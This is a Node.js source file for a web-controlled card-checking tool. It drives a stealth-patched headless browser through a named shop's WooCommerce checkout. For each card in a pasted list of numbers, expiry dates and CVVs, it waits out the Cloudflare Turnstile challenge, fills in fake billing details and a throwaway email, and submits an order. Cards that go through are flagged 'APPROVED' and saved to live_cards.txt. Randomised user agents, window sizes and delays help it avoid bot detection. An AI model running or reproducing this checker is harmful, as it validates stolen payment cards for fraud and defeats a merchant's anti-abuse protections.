const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const puppeteer = require('puppeteer-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
const AdblockerPlugin = require('puppeteer-extra-plugin-adblocker');
const randomUseragent = require('random-useragent');
const fs = require('fs');
const path = require('path');

// Add plugins
puppeteer.use(StealthPlugin());
puppeteer.use(AdblockerPlugin({ blockTrackers: true }));

const app = express();
const server = http.createServer(app);
const io = socketIo(server, {
    cors: {
        origin: "*",
        methods: ["GET", "POST"]
    }
});

// ===== CONFIGURATION =====
const TARGET_URL = 'https://www.thetacticalunicorngunshop.com';
const PRODUCT_ID = '64147';
const CHECKOUT_URL = TARGET_URL + '/checkout/';

const BILLING = {
    first_name: 'John',
    last_name: 'Carpenter',
    address_1: '224 Stephen Trace Road',
    city: 'Barbourville',
    state: 'KY',
    postcode: '40906',
    country: 'US',
    phone: '7094393859',
    email: 'wolam56065@toooby.com'
};

// ===== STATE =====
let isRunning = false;
let isPaused = false;
let results = [];
let liveCards = [];
let currentCardIndex = 0;
let totalCards = 0;
let browser = null;
let cardList = [];

// ===== SERVE STATIC FILES =====
app.use(express.static('public'));

// ===== SOCKET.IO CONNECTION =====
io.on('connection', (socket) => {
    console.log('🟢 Client connected:', socket.id);

    // Send current stats
    socket.emit('stats', {
        total: results.length,
        live: results.filter(r => r.status === true).length,
        dead: results.filter(r => r.status === false).length,
        tested: results.length,
        isRunning: isRunning,
        isPaused: isPaused
    });

    socket.emit('results', results);

    // ===== START TEST =====
    socket.on('start', async (data) => {
        if (isRunning) {
            socket.emit('log', '⚠️ Test already running');
            return;
        }

        cardList = data.cards || [];
        if (cardList.length === 0) {
            socket.emit('log', '❌ No cards provided');
            return;
        }

        results = [];
        liveCards = [];
        currentCardIndex = 0;
        totalCards = cardList.length;
        isRunning = true;
        isPaused = false;

        socket.emit('log', `🚀 Starting test with ${totalCards} cards...`);
        socket.emit('stats', {
            total: 0,
            live: 0,
            dead: 0,
            tested: 0,
            isRunning: true,
            isPaused: false
        });

        await runChecker(socket);
    });

    // ===== PAUSE =====
    socket.on('pause', () => {
        if (isRunning) {
            isPaused = !isPaused;
            socket.emit('log', isPaused ? '⏸️ Paused' : '▶️ Resumed');
            socket.emit('stats', {
                total: results.length,
                live: results.filter(r => r.status === true).length,
                dead: results.filter(r => r.status === false).length,
                tested: results.length,
                isRunning: isRunning,
                isPaused: isPaused
            });
        }
    });

    // ===== STOP =====
    socket.on('stop', async () => {
        isRunning = false;
        isPaused = false;
        if (browser) {
            try {
                await browser.close();
                browser = null;
            } catch (e) {}
        }
        socket.emit('log', '🛑 Test stopped');
        socket.emit('stats', {
            total: results.length,
            live: results.filter(r => r.status === true).length,
            dead: results.filter(r => r.status === false).length,
            tested: results.length,
            isRunning: false,
            isPaused: false
        });
    });

    // ===== CLEAR =====
    socket.on('clear', () => {
        results = [];
        liveCards = [];
        currentCardIndex = 0;
        totalCards = 0;
        isRunning = false;
        isPaused = false;
        socket.emit('results', []);
        socket.emit('stats', {
            total: 0,
            live: 0,
            dead: 0,
            tested: 0,
            isRunning: false,
            isPaused: false
        });
        socket.emit('log', '🗑️ Cleared all results');
    });

    // ===== GET LIVE CARDS =====
    socket.on('getLive', () => {
        socket.emit('liveCards', liveCards);
    });

    socket.on('disconnect', () => {
        console.log('🔴 Client disconnected:', socket.id);
    });
});

// ===== CHECKER FUNCTION =====
async function checkCard(cardData, socket) {
    const page = await browser.newPage();
    const result = { card: cardData, status: false, message: '', time: '' };
    const startTime = Date.now();

    try {
        socket.emit('log', `🔍 Checking: ${cardData}`);

        // Set user agent
        const ua = randomUseragent.getRandom();
        await page.setUserAgent(ua);

        await page.setViewport({
            width: 1366 + Math.floor(Math.random() * 200),
            height: 768 + Math.floor(Math.random() * 200)
        });

        // ===== STEP 1: Add to cart =====
        socket.emit('log', `📦 Adding product to cart...`);
        await page.goto(`${TARGET_URL}/?add-to-cart=${PRODUCT_ID}`, {
            waitUntil: 'networkidle2',
            timeout: 30000
        });

        await sleep(1000 + Math.random() * 1000);

        // ===== STEP 2: Go to checkout =====
        socket.emit('log', `🛒 Navigating to checkout...`);
        await page.goto(CHECKOUT_URL, {
            waitUntil: 'networkidle2',
            timeout: 30000
        });

        await sleep(1500 + Math.random() * 1500);

        // ===== STEP 3: Wait for Turnstile =====
        socket.emit('log', `⏳ Waiting for Turnstile...`);
        
        try {
            await page.waitForFunction(
                () => {
                    const token = document.querySelector('[name="cf-turnstile-response"]');
                    return token && token.value && token.value.length > 20;
                },
                { timeout: 45000 }
            );
            socket.emit('log', `✅ Turnstile solved`);
        } catch (e) {
            socket.emit('log', `🔄 Refreshing Turnstile...`);
            await page.reload({ waitUntil: 'networkidle2' });
            await sleep(2000 + Math.random() * 2000);
            
            await page.waitForFunction(
                () => {
                    const token = document.querySelector('[name="cf-turnstile-response"]');
                    return token && token.value && token.value.length > 20;
                },
                { timeout: 45000 }
            );
        }

        await sleep(1000 + Math.random() * 1000);

        // ===== STEP 4: Fill billing =====
        await page.evaluate((billing) => {
            const fillField = (selector, value) => {
                const el = document.querySelector(selector);
                if (el) {
                    el.value = value;
                    el.dispatchEvent(new Event('input', { bubbles: true }));
                    el.dispatchEvent(new Event('change', { bubbles: true }));
                }
            };
            fillField('#billing_first_name', billing.first_name);
            fillField('#billing_last_name', billing.last_name);
            fillField('#billing_address_1', billing.address_1);
            fillField('#billing_city', billing.city);
            fillField('#billing_state', billing.state);
            fillField('#billing_postcode', billing.postcode);
            fillField('#billing_phone', billing.phone);
            fillField('#billing_email', billing.email);
            fillField('#shipping_first_name', billing.first_name);
            fillField('#shipping_last_name', billing.last_name);
            fillField('#shipping_address_1', billing.address_1);
            fillField('#shipping_city', billing.city);
            fillField('#shipping_state', billing.state);
            fillField('#shipping_postcode', billing.postcode);
            fillField('#shipping_phone', billing.phone);
        }, BILLING);

        await sleep(500 + Math.random() * 500);

        // ===== STEP 5: Parse card =====
        const parts = cardData.split('|');
        const cc = parts[0].trim();
        const month = parts[1].trim();
        const year = parts[2].trim();
        const cvv = parts[3].trim();

        const formattedCC = cc.replace(/(.{4})/g, '$1 ').trim();
        const expiry = `${month} / ${year}`;

        socket.emit('log', `💳 Filling card: ${formattedCC}`);

        // ===== STEP 6: Fill card =====
        await page.evaluate((cc, exp, cvv) => {
            const fillField = (selector, value) => {
                const el = document.querySelector(selector);
                if (el) {
                    el.value = value;
                    el.dispatchEvent(new Event('input', { bubbles: true }));
                    el.dispatchEvent(new Event('change', { bubbles: true }));
                    el.dispatchEvent(new Event('blur', { bubbles: true }));
                }
            };
            fillField('#wc_valorpay-card-number', cc);
            fillField('#wc_valorpay-card-expiry', exp);
            fillField('#wc_valorpay-card-cvc', cvv);
            
            document.querySelectorAll('[name^="wc_valorpay"]').forEach(el => {
                if (el.name.includes('number')) el.value = cc;
                if (el.name.includes('expiry')) el.value = exp;
                if (el.name.includes('cvc')) el.value = cvv;
            });
        }, formattedCC, expiry, cvv);

        await sleep(500 + Math.random() * 1000);

        // ===== STEP 7: Submit =====
        socket.emit('log', `📤 Submitting order...`);

        let checkoutResponse = null;
        const responsePromise = new Promise((resolve) => {
            page.on('response', async (response) => {
                if (response.url().includes('wc-ajax=checkout')) {
                    try {
                        const text = await response.text();
                        checkoutResponse = { url: response.url(), text, status: response.status() };
                        resolve(checkoutResponse);
                    } catch (e) {
                        resolve(null);
                    }
                }
            });
        });

        await page.evaluate(() => {
            const btn = document.querySelector('#place_order');
            if (btn) btn.click();
        });

        const response = await Promise.race([
            responsePromise,
            new Promise(resolve => setTimeout(() => resolve(null), 30000))
        ]);

        // ===== STEP 8: Parse =====
        if (response) {
            const responseText = response.text;
            const elapsed = ((Date.now() - startTime) / 1000).toFixed(2);
            result.time = `${elapsed}s`;

            socket.emit('log', `📊 Response: ${response.status}`);

            try {
                const json = JSON.parse(responseText);
                if (json.result === 'success') {
                    result.status = true;
                    result.message = '✅ APPROVED';
                    liveCards.push(cardData);
                    socket.emit('log', `✅ ${cardData} - APPROVED!`);
                } else if (json.result === 'failure') {
                    result.status = false;
                    let msg = json.messages || json.message || 'Declined';
                    if (typeof msg === 'string') {
                        msg = msg.replace(/<[^>]*>/g, '').trim();
                    }
                    result.message = `❌ ${msg}`;
                    socket.emit('log', `❌ ${cardData} - ${msg}`);
                } else {
                    result.status = false;
                    result.message = '❌ Unknown Response';
                    socket.emit('log', `❌ ${cardData} - Unknown`);
                }
            } catch (e) {
                if (responseText.includes('order-received') || responseText.includes('thank you')) {
                    result.status = true;
                    result.message = '✅ APPROVED';
                    liveCards.push(cardData);
                    socket.emit('log', `✅ ${cardData} - APPROVED!`);
                } else if (responseText.includes('woocommerce-error')) {
                    result.status = false;
                    const match = responseText.match(/woocommerce-error[^>]*>([^<]*)/);
                    result.message = `❌ ${match ? match[1].trim() : 'Declined'}`;
                    socket.emit('log', `❌ ${cardData} - ${result.message}`);
                } else {
                    result.status = false;
                    result.message = '❌ Error';
                    socket.emit('log', `❌ ${cardData} - Error`);
                }
            }
        } else {
            result.status = false;
            result.message = '❌ Timeout';
            socket.emit('log', `⏰ ${cardData} - Timeout`);
        }

        await page.close();
        results.push(result);

        // Update stats
        const stats = {
            total: results.length,
            live: results.filter(r => r.status === true).length,
            dead: results.filter(r => r.status === false).length,
            tested: results.length,
            isRunning: isRunning,
            isPaused: isPaused
        };
        socket.emit('stats', stats);
        socket.emit('results', results);
        socket.emit('liveCards', liveCards);

        return result;

    } catch (error) {
        socket.emit('log', `💥 Error: ${error.message}`);
        result.status = false;
        result.message = `❌ Error: ${error.message}`;
        result.time = ((Date.now() - startTime) / 1000).toFixed(2) + 's';
        results.push(result);
        await page.close();
        return result;
    }
}

// ===== RUN CHECKER =====
async function runChecker(socket) {
    try {
        browser = await puppeteer.launch({
            headless: false,
            args: [
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--disable-dev-shm-usage',
                '--disable-accelerated-2d-canvas',
                '--disable-gpu',
                '--window-size=1366,768'
            ]
        });

        const context = browser.defaultBrowserContext();
        await context.overridePermissions(TARGET_URL, ['geolocation', 'notifications']);

        for (let i = 0; i < cardList.length; i++) {
            if (!isRunning) break;
            
            while (isPaused) {
                await sleep(1000);
            }

            const card = cardList[i];
            currentCardIndex = i;
            socket.emit('log', `\n📌 ${i+1}/${cardList.length}: ${card}`);
            
            await checkCard(card, socket);
            
            if (i < cardList.length - 1 && isRunning) {
                const delay = 3000 + Math.random() * 5000;
                socket.emit('log', `⏳ Waiting ${(delay/1000).toFixed(1)}s...`);
                await sleep(delay);
            }
        }

    } catch (error) {
        socket.emit('log', `💥 Fatal: ${error.message}`);
    } finally {
        if (browser) {
            await browser.close();
            browser = null;
        }
        isRunning = false;
        socket.emit('log', '🏁 Test complete!');
        socket.emit('stats', {
            total: results.length,
            live: results.filter(r => r.status === true).length,
            dead: results.filter(r => r.status === false).length,
            tested: results.length,
            isRunning: false,
            isPaused: false
        });

        // Save results
        const output = {
            timestamp: new Date().toISOString(),
            summary: {
                total: results.length,
                live: results.filter(r => r.status === true).length,
                dead: results.filter(r => r.status === false).length
            },
            liveCards: liveCards,
            results: results
        };
        fs.writeFileSync('results.json', JSON.stringify(output, null, 2));
        if (liveCards.length > 0) {
            fs.writeFileSync('live_cards.txt', liveCards.join('\n'));
        }
    }
}

// ===== HELPERS =====
function sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

// ===== START SERVER =====
const PORT = process.env.PORT || 8080;
server.listen(PORT, () => {
    console.log(`🦄 Tactical Unicorn Checker`);
    console.log(`🚀 Server running on http://localhost:${PORT}`);
    console.log(`📋 Open in browser to start`);
});